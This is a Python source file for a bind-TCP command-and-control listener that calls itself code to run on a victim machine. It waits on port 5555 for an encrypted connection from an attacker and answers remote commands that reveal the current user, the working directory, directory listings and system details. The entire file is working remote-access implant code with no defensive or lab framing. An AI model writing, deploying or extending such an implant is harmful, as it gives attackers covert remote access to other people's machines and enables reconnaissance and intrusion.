#!/usr/bin/env python3
"""
Bind TCP C2 Listener - Runs on Victim machine.
Listens for incoming connections from attacker client.
"""

import argparse
import socket
import sys
import subprocess
import platform
import json
import os
import getpass
from pathlib import Path

# Add parent directory to path for protocol import
sys.path.insert(0, str(Path(__file__).parent.parent))
from protocol import SecureChannel, ProtocolError


class BindC2Listener:
    def __init__(self, host: str, port: int, key: bytes):
        self.host = host
        self.port = port
        self.channel = SecureChannel(key)
        self.running = False
        self.server_sock = None
        self.client_sock = None
        self.client_addr = None
    
    def start(self):
        """Start listening for attacker connections."""
        self.server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        try:
            self.server_sock.bind((self.host, self.port))
            self.server_sock.listen(1)
            print(f"[+] Bind C2 Listener on {self.host}:{self.port}")
            print("[+] Waiting for attacker connection...")
            
            self.running = True
            self.client_sock, self.client_addr = self.server_sock.accept()
            print(f"[+] Connection from {self.client_addr[0]}:{self.client_addr[1]}")
            
            self._command_loop()
            
        except KeyboardInterrupt:
            print("\n[!] Listener interrupted")
        except Exception as e:
            print(f"[!] Listener error: {e}")
        finally:
            self._cleanup()
    
    def _command_loop(self):
        """Receive and execute commands from attacker."""
        while self.running:
            try:
                # Receive command
                data = self.channel.recv(self.client_sock)
                if data is None:
                    print("[!] Attacker disconnected")
                    break
                
                cmd = data.decode(errors='replace').strip()
                if not cmd:
                    continue
                
                if cmd == "exit":
                    print("[+] Received exit command")
                    break
                
                # Execute command and send response
                response = self._execute_command(cmd)
                self.channel.send(self.client_sock, response.encode())
                
            except ProtocolError as e:
                print(f"[!] Protocol error: {e}")
                break
            except Exception as e:
                error_msg = f"[!] Listener error: {e}"
                print(error_msg)
                try:
                    self.channel.send(self.client_sock, error_msg.encode())
                except:
                    break
    
    def _execute_command(self, cmd: str) -> str:
        """Execute a command and return output."""
        parts = cmd.split()
        if not parts:
            return "[!] Empty command"
        
        command = parts[0].lower()
        args = parts[1:] if len(parts) > 1 else []
        
        try:
            if command == "whoami":
                return getpass.getuser()
            
            elif command == "pwd":
                return os.getcwd()
            
            elif command == "ls":
                path = args[0] if args else "."
                try:
                    entries = os.listdir(path)
                    if not entries:
                        return f"[+] {path} is empty"
                    return "\n".join(sorted(entries))
                except FileNotFoundError:
                    return f"[!] Path not found: {path}"
                except PermissionError:
                    return f"[!] Permission denied: {path}"
                except NotADirectoryError:
                    return f"[!] Not a directory: {path}"
            
            elif command == "sysinfo":
                info = {
                    "hostname": platform.node(),
                    "system": platform.system(),
                    "release": platform.release(),
                    "version": platform.version(),
                    "machine": platform.machine(),
                    "processor": platform.processor(),
                    "python_version": platform.python_version(),
                    "user": getpass.getuser(),
                    "cwd": os.getcwd(),
                }
                return json.dumps(info, indent=2)
            
            else:
                return f"[!] Unknown command: {command}. Available: whoami, pwd, ls, sysinfo, exit"
                
        except Exception as e:
            return f"[!] Command execution error: {e}"
    
    def _cleanup(self):
        """Clean up sockets."""
        self.running = False
        if self.client_sock:
            try:
                self.client_sock.close()
            except:
                pass
        if self.server_sock:
            try:
                self.server_sock.close()
            except:
                pass
        print("[+] Listener shut down")


def main():
    parser = argparse.ArgumentParser(description="Bind TCP C2 Listener (runs on victim)")
    parser.add_argument("--host", default="0.0.0.0", help="Bind address (default: 0.0.0.0)")
    parser.add_argument("--port", type=int, default=5555, help="Listen port (default: 5555)")
    parser.add_argument("--key", required=True, help="Fernet encryption key (base64)")
    args = parser.parse_args()
    
    # Validate key
    try:
        key = args.key.encode() if isinstance(args.key, str) else args.key
        from cryptography.fernet import Fernet
        Fernet(key)
    except Exception as e:
        print(f"[!] Invalid key: {e}")
        sys.exit(1)
    
    listener = BindC2Listener(args.host, args.port, key)
    listener.start()


if __name__ == "__main__":
    main()